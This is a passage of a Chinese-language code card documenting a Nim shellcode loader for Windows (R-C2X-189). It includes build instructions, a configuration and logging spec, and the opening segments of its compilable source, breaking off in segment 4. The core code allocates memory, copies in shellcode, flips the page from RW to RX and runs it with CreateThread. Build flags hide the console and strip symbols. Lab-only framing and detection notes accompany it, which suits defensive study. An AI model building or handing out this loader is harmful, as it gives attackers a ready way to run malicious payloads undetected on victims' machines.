# Nim 版 Shellcode 加载器（R-C2X-189）
语言/运行时：Nim 2.0+（C 后端；含 GC 与标准库静态链接） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Nim 2.0+（2.4.4 / 2.2.16 于 2026-12-14 核对）、`winim` 2024 版（nimble 安装）、MinGW-w64 gcc（Nim C 后端）、Windows SDK / `kernel32.dll` ｜ 前提与权限：仅自有隔离靶场进程或自建测试虚拟机；仅自备测试 shellcode；当前进程拥有 `VirtualAlloc`/`VirtualProtect`/`CreateThread` 权限，无需管理员或跨进程权限 ｜ 动作：`staticRead` 编译期嵌入或读取自备 shellcode → `VirtualAlloc(RW)` → `copyMem` → `VirtualProtect(RX)` → `CreateThread` → `WaitForSingleObject` → `CloseHandle`/`VirtualFree`；`--selftest`/`--inspect` 只读 ｜ 占位符：`<SHELLCODE_BIN>`、`<OUT_EXE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<LOG_FILE>`、`<SHELLCODE_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-189 的完整可编译 Nim 单文件实现，源文件保存为 `loader.nim`（UTF-8 无 BOM）。它在**自己的当前进程**内把自备的测试 shellcode 从只读字节区或本地文件装入 `MEM_PRIVATE` 页，按 `VirtualAlloc(PAGE_READWRITE)` → `copyMem` → `VirtualProtect(PAGE_EXECUTE_READ)` → `CreateThread` → `WaitForSingleObject` 的顺序执行并等待结束，最后关闭线程句柄、释放私有页。用途是让防守方与学习者在隔离靶场中理解 Nim 版加载器的**编译期嵌入方式、Win32 调用顺序、GUI 子系统与静态特征**、运行期页保护变化及对应的主机遥测面。

本卡不实现网络下载、C2 通信、跨进程注入、持久化、权限提升或真实恶意载荷；shellcode 只来自读者自备的测试文件（如自行编译的回环测试桩），不写真实域名、公网 IP、令牌、密钥或外部服务地址。所有示例仅使用 `127.0.0.1` 与仓库相对路径作为隔离靶场默认值。程序默认把 JSON Lines 日志写到 `<LOG_FILE>`（D02 第 2.4 节），以适配 `--app:gui` 没有控制台的构建形态；`--selftest` 与 `--inspect` 只做配置核对与静态特征说明，不读 shellcode、不分配内存、不创建线程。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。本卡为静态撰写与文档核对，**未在本机编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **`winim/lean` 与类型投影**。`import winim/lean` 只引入常用 Win32 定义，避免完整 `winim` 的大体积符号表，但 `VirtualAlloc`、`VirtualProtect`、`CreateThread`、`WaitForSingleObject` 及其常量 `MEM_COMMIT`、`MEM_RESERVE`、`PAGE_READWRITE`、`PAGE_EXECUTE_READ`、`INFINITE`、`LPTHREAD_START_ROUTINE` 均可用。长度参数要求 `SIZE_T`，故用 `sc.len.csize_t`；`VirtualProtect` 的旧保护输出参数要求可写地址，故声明 `var old: DWORD` 并传 `addr old`；线程入口是函数指针类型，故用 `cast[LPTHREAD_START_ROUTINE](buf)` 把数据指针转为可执行入口。位数必须与 Windows x64 一致，32 位 Nim 生成的指针与 `LPTHREAD_START_ROUTINE` 无法承载 x64 入口。
2. **清单行的最小等价形式（教学对照，非下方拼合源码）**。交付清单给出的核心链如下；本卡源码保留每一步与参数语义，但把两处 `discard` 改为显式返回值检查，以便教学时明确失败分支与回滚时机：

```nim
import winim/lean
let buf = VirtualAlloc(nil, sc.len.csize_t, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
copyMem(buf, unsafeAddr sc[0], sc.len)
var old: DWORD
discard VirtualProtect(buf, sc.len.csize_t, PAGE_EXECUTE_READ, addr old)
let h = CreateThread(nil, 0, cast[LPTHREAD_START_ROUTINE](buf), nil, 0, nil)
discard WaitForSingleObject(h, INFINITE)
```

条件：仅在隔离靶场教学对照阅读，`sc` 为已读入内存的非空自备测试字节序列；本段仅示意最小调用顺序，错误处理与页释放见下方分段源码。
检测/噪声：编译后运行将产生当前进程内 `VirtualAlloc`/`VirtualProtect`（RW→RX）页保护变化与 `CreateThread` 线程创建遥测，不跨进程。

3. **`const sc {.emit? }` 与 `staticRead("<SHELLCODE_BIN>")` 的差别**。Nim 的 `{.emit.}` 编译指示可以把 C 片段直接嵌入生成的 C 代码，`{.emit? }` 形式只在声明被使用时发射；常见写法是把字节数组声明为 `const sc {.emit? }` 或 `const sc: array[...]`，但手写数组要求预先知道长度且难以维护。改用 `staticRead("<SHELLCODE_BIN>")` 时，编译器在编译期读取文件字节并生成字符串字面量，`<SHELLCODE_BIN>` 是构建期替换的路径占位符，不写死真实载荷路径。本卡用 `CSKF_SHELLCODE_BIN` 字符串常量承载该路径（`{.strdefine.}` 可由 `-d:CSKF_SHELLCODE_BIN=...` 覆盖），配合 `-d:cskfEmbed` 启用 `staticRead`；编译期嵌入意味着字节留在最终 PE 的只读/数据段，属于静态可提取特征。未启用 `-d:cskfEmbed` 时走 `<SHELLCODE_FILE>` 运行期读取，便于只分发一份加载器而不把载荷编进镜像。
4. **`VirtualAlloc` 与 `copyMem` 的顺序依赖**。`MEM_COMMIT or MEM_RESERVE` 一步完成保留与提交，返回 `PAGE_READWRITE` 的私有页；先 `copyMem` 后改保护是因为 RW 页可直接写，若先设 `PAGE_EXECUTE_READ` 再写会触发访问违例。`copyMem` 第三个参数是**字节数**，对 `seq[byte]` 等于 `sc.len`；`unsafeAddr sc[0]` 要求 `sc` 非空，因此 `loadShellcode` 在进入本链前拒绝 0 字节输入。`VirtualAlloc` 返回 `nil` 时按 `GetLastError()` 区分权限错误（4 / `E_PERM`）与内部错误（2 / `E_INTERNAL`），不继续执行 `copyMem`。
5. **`VirtualProtect` 的旧保护与 `discard` 风险**。清单行中 `discard VirtualProtect(buf, sc.len.csize_t, PAGE_EXECUTE_READ, addr old)` 忽略 `BOOL` 返回值；若页保护因策略（CFG/ACG、EDR 钩子、内存限制）未能切换，随后 `CreateThread` 会在不可执行页上启动并立即抛出 `STATUS_ACCESS_VIOLATION`。教学实现检查返回值，并在失败时记 `mem.protect_failed`、由 `run` 的清理路径释放刚分配的 RW 页。`var old: DWORD` 保存原始保护值，本卡在线程结束后释放整页而非写回 `old`，因为 `VirtualFree(..., MEM_RELEASE)` 直接回收地址空间；若改成常驻内存并恢复保护，才需要把 `old` 传回 `VirtualProtect`。
6. **`CreateThread` 与 `WaitForSingleObject(h, INFINITE)` 的生命周期**。`CreateThread` 在当前进程创建线程，入口即 `buf`；这属于**同进程内执行**（常归入 T1055 进程注入大类下的自注入形态，也常与 T1620 Reflective Code Loading 对照），不涉及 `OpenProcess`/`CreateRemoteThread`。`WaitForSingleObject(h, INFINITE)` 使加载器主线程阻塞到壳代码线程结束，因此 `--app:gui` 下进程会无窗口静默驻留直至线程返回；若自备测试桩调用 `ExitProcess`，`WaitForSingleObject` 与 `CloseHandle`/`VirtualFree` 都不会执行。教学选项 `--wait-ms` 允许改成有限等待，超时记 `E_TIMEOUT`（退出 2），且**不释放**可能仍被线程引用的页，避免释放正在执行的内存。
7. **编译参数逐项含义**。`nim c -d:release -d:danger --app:gui --opt:size --passC:-Os --passL:-s -o:<OUT_EXE> loader.nim`：`-d:release` 关闭调试检查并启用优化；`-d:danger` 进一步去掉运行时断言与数组边界检查（体积更小，但教学时建议先不加该项以保留检查）；`--app:gui` 使 PE 子系统为 `IMAGE_SUBSYSTEM_WINDOWS_GUI`（2），无控制台窗口；`--opt:size` 选择 Nim 侧体积优化，`--passC:-Os` 把 `-Os` 传给 MinGW-w64 gcc，`--passL:-s` 让链接器剥离符号；`-o:<OUT_EXE>` 指定输出路径；`-d:strip` 可选，可在 Nim 侧进一步剥离符号，但会同时抹掉下面要观测的 `NimMain`/`nimFrame`/`nimGC` 等符号，做静态特征教学时应先编译一个不带 `-d:strip` 与 `--passL:-s` 的对照产物。
8. **默认静态特征与观测预览**。Nim C 后端默认链接 GC 与标准库，即使只调用 4 个 Win32 API，默认产物体积也明显大于同等 C 加载器；未 strip 时可见 `NimMain`、`nimFrame`、`nimGC` 等符号，以及 `Nim` 版本字符串与编译器路径字符串；`--app:gui` 对应 PE 可选头 `Subsystem = 2`（无控制台）；导入表含 `kernel32.dll` 的 `VirtualAlloc`、`VirtualProtect`、`CreateThread`（以及等待与句柄关闭函数）。这些是**编译工具链指纹**，不是恶意行为证明，需要与运行期页保护翻转、线程创建和进程上下文关联判断。
9. **工具链准备与版本核对**。隔离靶机先核对 `nim --version`（期望 Nim 2.0+，D02 第 8 节核对时官方版本为 2.4.4 与 2.2.16）、`nimble install winim`（2024 版，以本地 `nimble info winim` 与包内 LICENSE 为准）以及 MinGW-w64 gcc 的可用性（Nim C 后端在 Windows 上默认调用 gcc 生成目标文件并链接）。编译期嵌入还需先备好 `<SHELLCODE_BIN>` 指向的自备测试字节并确认大小在 1 B–16 MiB；未就绪时不要加 `-d:cskfEmbed`，否则 `staticRead` 在编译期就失败。版本差异（如不同 Nim 2.x 对 `--opt:size`/`-d:strip` 的处理）以本机 `nim --help` 与产物核对为准，本卡未在本机编译。
10. **`{.strdefine.}` 与日志目标的取舍**。源码用 `const CSKF_*_DEFAULT {.strdefine.}: string` 承接 D02 第 2.1 节编译期默认宏，例如 `-d:CSKF_LOG_LEVEL_DEFAULT=DEBUG` 可改变默认级别，但仍被 `CSKF_LOG_LEVEL` 环境变量与 `--log-level` 覆盖。`--app:gui` 不创建控制台，`echo`/`stderr` 在直接双击运行时不可见，因此程序默认写 `<LOG_FILE>`（`./cskf.jsonl`），仅在显式 `--log-stderr` 时改写到 `stderr`；教学核对建议用 `--selftest --log-stderr` 并重定向输出，避免把日志留在公共目录。

## 配置、占位符与日志

本卡用到的 D02 第 2 节占位符如下（命令行专有参数不扩展 D02 占位符表）：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层须为对象、无重复键 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别不写 |
| `<LOG_FILE>` | path，默认 `./cskf.jsonl`；JSON Lines 追加写 | `log_file` | `CSKF_LOG_FILE` | `CSKF_LOG_FILE_DEFAULT` | `--log-file`、`--log-stderr` | 适配 `--app:gui` 无控制台；`--log-stderr` 覆盖为写 `stderr` |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；1 B–16 MiB | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode-file` | 未启用编译期嵌入时的运行期自备 shellcode 读取路径 |

构建期占位符按清单行原样使用，分别对应编译器输出与 `staticRead` 输入：

| 占位符 | 含义 | 注入方式 | 约束 |
| --- | --- | --- | --- |
| `<SHELLCODE_BIN>` | `staticRead` 在编译期读取的自备 shellcode 文件路径 | 修改源码常量默认值或传 `-d:cskfEmbed -d:CSKF_SHELLCODE_BIN=<相对路径>` | 仅自备测试字节，路径相对编译工作目录，1 B–16 MiB；不提交二进制 |
| `<OUT_EXE>` | Nim C 后端生成的 PE 输出路径 | `-o:<OUT_EXE>` | 仅编译产物，不提交入库；清理时删除 |

本卡自有程序选项（命令行专有）：`--embedded`（强制使用编译期 `staticRead` 字节，需以 `-d:cskfEmbed` 编译）、`--wait-ms <ms>`（线程等待上限，1–3600000，默认 `INFINITE`）、`--selftest`（只读配置与路径核对）、`--inspect`（只读打印预期静态特征清单）、`--help`。

合并顺序：命令行 > `CSKF_*` 环境变量 > JSON 字段 > `{.strdefine.}` 编译期默认宏。默认配置文件不存在时跳过文件层；显式 `--config` 或 `CSKF_CONFIG` 不存在/不可读退出 1（拒绝访问退出 4）；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB 退出 3（`E_JSON`）；字段类型不符退出 3（`E_VERIFY`）；路径含 `..`、超 260 字符或 `<LOG_LEVEL>` 非枚举退出 1（`E_ARG`）。

隔离靶场 `cskf.json` 示例（仅本卡字段，可用 `jq -e . cskf.json >/dev/null` 校验，jq 1.7+）：

```json
{
  "log_level": "INFO",
  "log_file": "./cskf.jsonl",
  "shellcode_file": "./payload/shellcode.bin"
}
```
条件：仅在隔离靶场临时目录使用；不含真实令牌、凭据与主机信息，测试后删除，不提交入库。
检测/噪声：读取配置文件本身不产生目标侧改动；`config.loaded` 只记合并后的日志级别与模式标记，不打印配置原文、shellcode 字节或绝对路径。

`stderr` 或 `<LOG_FILE>` 按 D02 第 4 节输出 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `nimloader`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名：`selftest.begin`、`selftest.ok`、`inspect.features`、`config.loaded`、`shellcode.loaded`、`mem.allocated`、`mem.protected`、`thread.created`、`thread.wait_ok`、`mem.released`、`mem.release_skipped`、`mem.protect_failed`、`fatal`。日志对载荷只记总长度与前 16 字节十六进制，符合 D02 第 4.3 节脱敏要求。

一条虚构的成功流程日志示例（时间戳与前缀为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"nimloader","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config merged: log_level=INFO"}
{"ts":"2026-12-22T08:00:00.125Z","level":"INFO","component":"nimloader","event":"shellcode.loaded","session_id":"","task_id":"","rc":0,"msg":"shellcode ready: prefix16=00000000000000000000000000000000","bytes":64}
{"ts":"2026-12-22T08:00:00.126Z","level":"INFO","component":"nimloader","event":"mem.allocated","session_id":"","task_id":"","rc":0,"msg":"MEM_PRIVATE RW buffer filled","bytes":64}
{"ts":"2026-12-22T08:00:00.127Z","level":"INFO","component":"nimloader","event":"mem.protected","session_id":"","task_id":"","rc":0,"msg":"private page RW->RX"}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"nimloader","event":"mem.released","session_id":"","task_id":"","rc":0,"msg":"MEM_PRIVATE buffer released","duration_ms":17}
```
条件：仅在已授权隔离靶场运行；`<LOG_FILE>` 由调用方控制在仅当前用户可读写的临时目录，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c . cskf.jsonl >/dev/null` 校验。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、长度、前 16 字节十六进制前缀与结果，不含完整载荷、密钥或绝对路径。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 成功；`--inspect` 成功；shellcode 加载、RW→RX、线程创建与等待、句柄与页清理全部成功 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值；`--wait-ms` 越界或非整数；`<LOG_LEVEL>` 非枚举；路径含 `..` 或超 260 字符；显式 `--config` 不存在；`<SHELLCODE_FILE>` 不存在（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | `VirtualAlloc`/`CreateThread` 非权限类失败；`WaitForSingleObject` 超时或 `WAIT_FAILED`；未预期 `CatchableError` |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB（`E_JSON`）；字段类型不符、shellcode 为空或超 16 MiB、`--embedded` 但未以 `-d:cskfEmbed` 编译（`E_VERIFY`） |
| 4 | `E_PERM` | `VirtualAlloc`/`VirtualProtect` 返回 `ERROR_ACCESS_DENIED`（5）或 `ERROR_INVALID_ADDRESS`（487）；配置文件或 shellcode 文件读取被拒 |

本卡事件名与静态编译开关对照（便于按题检索段与观测点）：

| 事件名 | 产生段 | 含义与关键字段 |
| --- | --- | --- |
| `config.loaded` | 第 10 段 | 四层合并完成，`msg` 只含 `log_level` |
| `shellcode.loaded` | 第 10 段 | 载荷就绪，`bytes` 为总长度、`msg` 含前 16 字节十六进制 |
| `mem.allocated` / `mem.protected` | 第 8、9 段 | `VirtualAlloc(RW)` 与 `VirtualProtect(RX)` 成功点，后者对应 RW→RX 翻转 |
| `thread.created` / `thread.wait_ok` | 第 9 段 | `CreateThread` 与 `WaitForSingleObject` 返回 `WAIT_OBJECT_0` |
| `mem.released` / `mem.release_skipped` | 第 8、10 段 | `VirtualFree` 成功或因等待超时放弃释放 |
| `selftest.begin` / `selftest.ok` / `inspect.features` | 第 6 段 | 只读分支，无内存写入与线程创建 |
| `fatal` | 第 11 段 | `err` 为 `E_*` 短码加简短原因，无路径与载荷字节 |

编译期开关与环境变量对应：`-d:cskfEmbed` 启用 `staticRead(CSKF_SHELLCODE_BIN)`；`-d:CSKF_SHELLCODE_BIN=payload/shellcode.bin` 指定 `<SHELLCODE_BIN>`；`-d:CSKF_LOG_LEVEL_DEFAULT=DEBUG` / `-d:CSKF_LOG_FILE_DEFAULT=./cskf.jsonl` / `-d:CSKF_SHELLCODE_FILE_DEFAULT=./payload/shellcode.bin` 对应 D02 编译期宏；`-d:strip` 与 `--passL:-s` 只影响符号保留，不改变运行期调用链。

构建：`nim c -d:release -d:danger --app:gui --opt:size --passC:-Os --passL:-s -o:<OUT_EXE> loader.nim`（Nim 2.0+、winim 2024、MinGW-w64 gcc；`-d:strip` 可选；静态特征对照另编一份不加 `--passL:-s` 与 `-d:strip` 的产物；编译产物不提交）。

校验：`<OUT_EXE> --selftest --log-stderr` 只读核对配置与路径并输出 `selftest ok`、`<OUT_EXE> --inspect --log-stderr` 打印预期静态特征清单（均不分配内存或创建线程），另用 `jq -e . cskf.json >/dev/null` 校验示例配置（jq 1.7+）。

## 代码单元

源码按职责分为 11 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `loader.nim`。

### 1. 文件头、编译期开关与类型定义

本段给出 `loader.nim` 的编译前提、Nim 标准库与 `winim/lean` 导入、D02 编译期默认宏（`{.strdefine.}`）、`<SHELLCODE_BIN>` 路径常量、上限常量以及 `Options`/`Config`/`CardError` 类型。`fail` 是统一受控失败入口，把 D02 退出码与短码带到 `main` 输出 fatal 日志。

```nim
## loader.nim 第 1/11 段：文件头、编译期开关与类型定义
## R-C2X-189 Nim 版 Shellcode 加载器：仅自有隔离靶场进程、仅自备测试 shellcode。
## 依赖 Nim 2.0+ C 后端、winim 2024 与 MinGW-w64 gcc；输出 Windows x64 PE。
import std/[json, os, parseutils, strutils, times]
# winim/lean 只导入常用 Win32 定义，仍包含 VirtualAlloc/VirtualProtect/CreateThread 及所需常量。
import winim/lean

# D02 第 2.1 节编译期默认宏：可用 -d:CSKF_*_DEFAULT=... 覆盖，默认仅回环靶场相对路径。
const
  CSKF_CONFIG_DEFAULT {.strdefine.}: string = "./cskf.json"
  CSKF_LOG_LEVEL_DEFAULT {.strdefine.}: string = "INFO"
  CSKF_LOG_FILE_DEFAULT {.strdefine.}: string = "./cskf.jsonl"
  CSKF_SHELLCODE_FILE_DEFAULT {.strdefine.}: string = "./payload/shellcode.bin"
  # <SHELLCODE_BIN> 的路径载体：-d:cskfEmbed 时由 staticRead 在编译期读入字节。
  CSKF_SHELLCODE_BIN {.strdefine.}: string = "payload/shellcode.bin"

const
  kMaxCfgBytes = 1048576         # D02 第 2.4 节：配置文件上限 1 MiB
  kMaxPathLen = 260              # D02 第 2.1 节：路径长度上限 260 字符
  kMaxShellcodeBytes = 16777216  # D02 第 2.4 节：shellcode 文件上限 16 MiB
  kComponent = "nimloader"       # D02 第 4.1 节：日志 component 固定短名
  kExitOk = 0                    # D02 第 5.1 节：成功
  kExitArg = 1                   # 参数错误/未找到
  kExitOp = 2                    # 网络或运行期内部错误、超时
  kExitVerify = 3                # 校验失败（JSON、编码、大小）
  kExitPerm = 4                  # 权限不足

type
  # CardError 携带 D02 退出码与短码，由 main 统一写 fatal 日志，避免各处重复格式化。
  CardError = ref object of CatchableError
    code: int
    shortCode: string

  # Options 只保存命令行层显式给出的值；空串表示“本层未设置”，由合并流程回退到下层。
  Options = object
    configPath: string
    configExplicit: bool
    logLevel: string
    logFile: string
    logToStderr: bool
    shellcodeFile: string
    embedMode: bool
    waitMs: int64                # -1 表示 INFINITE，正数为有界等待毫秒数
    selftest: bool
    inspect: bool
    help: bool

  # Config 是四层合并后的最终配置；程序只在合并完成后读取这里的值。
  Config = object
    logLevel: string
    logFile: string
    logToStderr: bool
    shellcodeFile: string
    waitMs: int64

# 受控失败入口：code 取 D02 第 5.1 节 0–4，shortCode 取第 5.2 节 E_* 短码。
proc fail(code: int, shortCode, detail: string) {.noreturn.} =
  var e = newException(CardError, detail)  # 构造带短码的可捕获异常
  e.code = code                            # 写入进程退出码分类
  e.shortCode = shortCode                  # 写入 fatal 日志 err 前缀
  raise e
```
条件：见卡头前提；`winim/lean` 与 `{.strdefine.}` 需要 Nim 2.0+，C 后端需要 MinGW-w64 gcc 在 `PATH` 中。
检测/噪声：无独立行为，随主流程（`<OUT_EXE>` 启动）触发；`{.strdefine.}` 宏值会进入生成的 C 源码与字符串表，不写真实地址或凭据。

### 2. 命令行参数解析

本段解析 `--config`、`--log-level`、`--log-file`、`--log-stderr`、`--shellcode-file`、`--embedded`、`--wait-ms`、`--selftest`、`--inspect` 与 `--help`。只解释本卡用到的参数；未知选项、缺值、非整数或越界的 `--wait-ms` 均按 `E_ARG`（退出 1）失败，不进入配置合并。

```nim
## loader.nim 第 2/11 段：命令行参数解析
## 输入 commandLineParams()，输出 Options；未知参数、缺值或 --wait-ms 非法以 E_ARG(1) 退出。
proc usage() =
  # 帮助文本直接写 stderr，避免 --app:gui 下依赖控制台窗口可见。
  stderr.writeLine("usage: loader [--config PATH] [--log-level LEVEL] [--log-file PATH]")
  stderr.writeLine("              [--log-stderr] [--shellcode-file PATH] [--embedded]")
  stderr.writeLine("              [--wait-ms MS] [--selftest] [--inspect] [--help]")
  stderr.writeLine("levels: DEBUG INFO WARN ERROR; --wait-ms 1..3600000 (default INFINITE)")

proc parseArgs(args: seq[string]): Options =
  # 默认 waitMs=-1 对应 WaitForSingleObject 的 INFINITE，与清单行一致。
  result = Options(waitMs: -1)
  var i = 0
  while i < args.len:
    let a = args[i]
    # 开关型参数无值，直接置位；--help 优先返回，由 run 跳过全部配置读取。
    case a
    of "--help", "-h": result.help = true
    of "--selftest": result.selftest = true
    of "--inspect": result.inspect = true
    of "--log-stderr": result.logToStderr = true
    of "--embedded":
      result.embedMode = true      # 选择编译期 staticRead 字节而非运行期文件
    of "--config", "--log-level", "--log-file", "--shellcode-file", "--wait-ms":
      if i + 1 >= args.len:
        fail(kExitArg, "E_ARG", "missing value for " & a)
      let v = args[i + 1]
      inc i                        # 跳过刚消费的参数值，避免被当成未知选项
      case a
      of "--config":
        result.configPath = v
        result.configExplicit = true  # 显式指定时，文件不存在按 E_ARG 失败
      of "--log-level": result.logLevel = v
      of "--log-file": result.logFile = v
      of "--shellcode-file": result.shellcodeFile = v
      of "--wait-ms":
        var n = 0
        try:
          n = parseInt(v)          # 只接受十进制整数，拒绝 "1s"/负数等非数字
        except ValueError:
          fail(kExitArg, "E_ARG", "invalid --wait-ms value")
        if n < 1 or n > 3600000:
          fail(kExitArg, "E_ARG", "--wait-ms out of range 1..3600000")
        result.waitMs = int64(n)   # 强制有界等待，避免 GUI 进程无限驻留
    else:
      # 未知选项只回显前 64 字符，防止命令行意外带入敏感长字符串。
      let shown = if a.len > 64: a[0..63] else: a
      fail(kExitArg, "E_ARG", "unknown option: " & shown)
    inc i
```
条件：见卡头前提；`--embedded` 需在构建时加 `-d:cskfEmbed` 才有编译期字节可用。
检测/噪声：参数解析本身不产生内存或线程行为；进程创建记录（Sysmon 1 / 安全日志 4688）会出现 `--config`、`--log-file` 等命令行文本，不含载荷字节或真实凭据。

### 3. JSON 配置文本校验与对象读取

本段实现 `isValidUtf8`、`hasDuplicateTopKeys` 与 `readJsonObject`，在调用 `std/json.parseJson` 之前按 D02 第 3.2 节把 BOM、非 UTF-8、超 1 MiB、顶层重复键与顶层非对象全部拒掉，返回 `E_JSON`（退出 3）。显式指定但文件不存在返回 `E_ARG`（退出 1），默认路径不存在则返回 `JNull` 交由上层跳过文件层。

```nim
## loader.nim 第 3/11 段：JSON 配置文本校验与对象读取
## 输入配置路径与是否显式指定；输出 JsonNode 或按 D02 抛出 E_ARG/E_JSON/E_PERM。
proc isValidUtf8(s: string): bool =
  # 逐码点核对 UTF-8 边界与代理区，拒绝 parseJson 可能放过的非法字节序列。
  var i = 0
  while i < s.len:
    let b = ord(s[i])
    if b <= 0x7F:
      inc i                        # ASCII 单字节直接通过
    elif b >= 0xC2 and b <= 0xDF:
      if i + 1 >= s.len or (ord(s[i + 1]) and 0xC0) != 0x80: return false
      i += 2                       # 两字节序列：续字节必须 10xxxxxx
    elif b >= 0xE0 and b <= 0xEF:
      if i + 2 >= s.len: return false
      let b1 = ord(s[i + 1])
      let b2 = ord(s[i + 2])
      if (b1 and 0xC0) != 0x80 or (b2 and 0xC0) != 0x80: return false
      if b == 0xE0 and b1 < 0xA0: return false  # 拒绝过短编码
      if b == 0xED and b1 > 0x9F: return false  # 拒绝 UTF-16 代理码点
      i += 3
    elif b >= 0xF0 and b <= 0xF4:
      if i + 3 >= s.len: return false
      let b1 = ord(s[i + 1])
      let b2 = ord(s[i + 2])
      let b3 = ord(s[i + 3])
      if (b1 and 0xC0) != 0x80 or (b2 and 0xC0) != 0x80 or (b3 and 0xC0) != 0x80: return false
      if b == 0xF0 and b1 < 0x90: return false  # 拒绝过短编码
      if b == 0xF4 and b1 > 0x8F: return false  # 超出 U+10FFFF
      i += 4
    else:
      return false                 # 孤立续字节或 0xC0/0xC1/0xF5..0xFF
  return true

proc hasDuplicateTopKeys(raw: string): bool =
  # 只扫描顶层对象键，跳过键值中的字符串、数组与嵌套对象；语法错误留待 parseJson 判定。
  var seen = newSeq[string]()
  var i = 0
  while i < raw.len and raw[i] in {' ', '\t', '\r', '\n'}: inc i
  if i >= raw.len or raw[i] != '{': return false
  inc i
  while i < raw.len:
    while i < raw.len and raw[i] in {' ', '\t', '\r', '\n'}: inc i
    if i >= raw.len or raw[i] == '}': break
    if raw[i] == ',': inc i; continue
    if raw[i] != '"': return false
    var key = ""
    inc i                          # 跳过起始引号
    while i < raw.len and raw[i] != '"':
      if raw[i] == '\\' and i + 1 < raw.len:
        key.add(raw[i]); key.add(raw[i + 1]); i += 2  # 保留转义形态作为唯一性判据
      else:
        key.add(raw[i]); inc i
    if i >= raw.len: return false
    inc i                          # 跳过结束引号
    if key in seen: return true    # 顶层重复键：按 D02 记 E_JSON
    seen.add(key)
    while i < raw.len and raw[i] in {' ', '\t', '\r', '\n'}: inc i
    if i < raw.len and raw[i] == ':': inc i
    var depth = 0
    while i < raw.len:
      let c = raw[i]
      if c == '"':
        inc i                      # 值内字符串整体跳过，其中的逗号与大括号不计深度
        while i < raw.len and raw[i] != '"':
          if raw[i] == '\\' and i + 1 < raw.len: i += 2
          else: inc i
        if i < raw.len: inc i
        continue
      if c in {'{', '['}: inc depth
      elif c in {'}', ']'}:
        if depth == 0: break
        dec depth
      elif c == ',' and depth == 0: break
      inc i
  return false

proc readJsonObject(path: string, explicit: bool): JsonNode =
  # 默认路径缺失时返回 JNull，让合并流程继续使用环境变量与编译期宏。
  if not fileExists(path):
    if explicit: fail(kExitArg, "E_ARG", "explicit config file not found")
    return newNil()
  var raw: string
  try:
    raw = readFile(path)
  except IOError, OSError:
    fail(kExitPerm, "E_PERM", "config file read denied")
  if raw.len > kMaxCfgBytes: fail(kExitVerify, "E_JSON", "config exceeds 1 MiB")
  if raw.len >= 3 and raw[0] == '\xEF' and raw[1] == '\xBB' and raw[2] == '\xBF':
    fail(kExitVerify, "E_JSON", "UTF-8 BOM not allowed")
  if not isValidUtf8(raw): fail(kExitVerify, "E_JSON", "invalid UTF-8 in config")
  if hasDuplicateTopKeys(raw): fail(kExitVerify, "E_JSON", "duplicate top-level key")
  try:
    result = parseJson(raw)
  except JsonParsingError:
    fail(kExitVerify, "E_JSON", "JSON syntax error")
  if result.kind != JObject:
    fail(kExitVerify, "E_JSON", "top-level JSON must be object")
```
条件：见卡头前提；配置文件为 UTF-8 无 BOM 的合法 JSON 对象，显式指定时须可读。
检测/噪声：读取配置文件产生文件读审计（如 Sysmon 11 在启用 FileRead 时才有记录，默认 Sysmon 不记录读）；失败只写 `fatal` 短码，不回显配置内容。

### 4. D02 四层配置合并与最终校验

本段按 D02 第 2.1 节把编译期宏、JSON 字段、`CSKF_*` 环境变量与命令行依次叠合，再校验 `<LOG_LEVEL>` 枚举与路径长度、`..` 越界和 NUL 字节。字段类型不符记 `E_VERIFY`（退出 3），取值非法记 `E_ARG`（退出 1）。

```nim
## loader.nim 第 4/11 段：D02 四层配置合并与最终校验
## 合并优先级：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏；结果写入 Config。
proc jsonStringField(node: JsonNode, key: string): string =
  # 只读取本卡声明的字段；类型不符按 D02 第 3.2 节归 E_VERIFY(3)。
  if not node.hasKey(key): return ""
  if node[key].kind != JString:
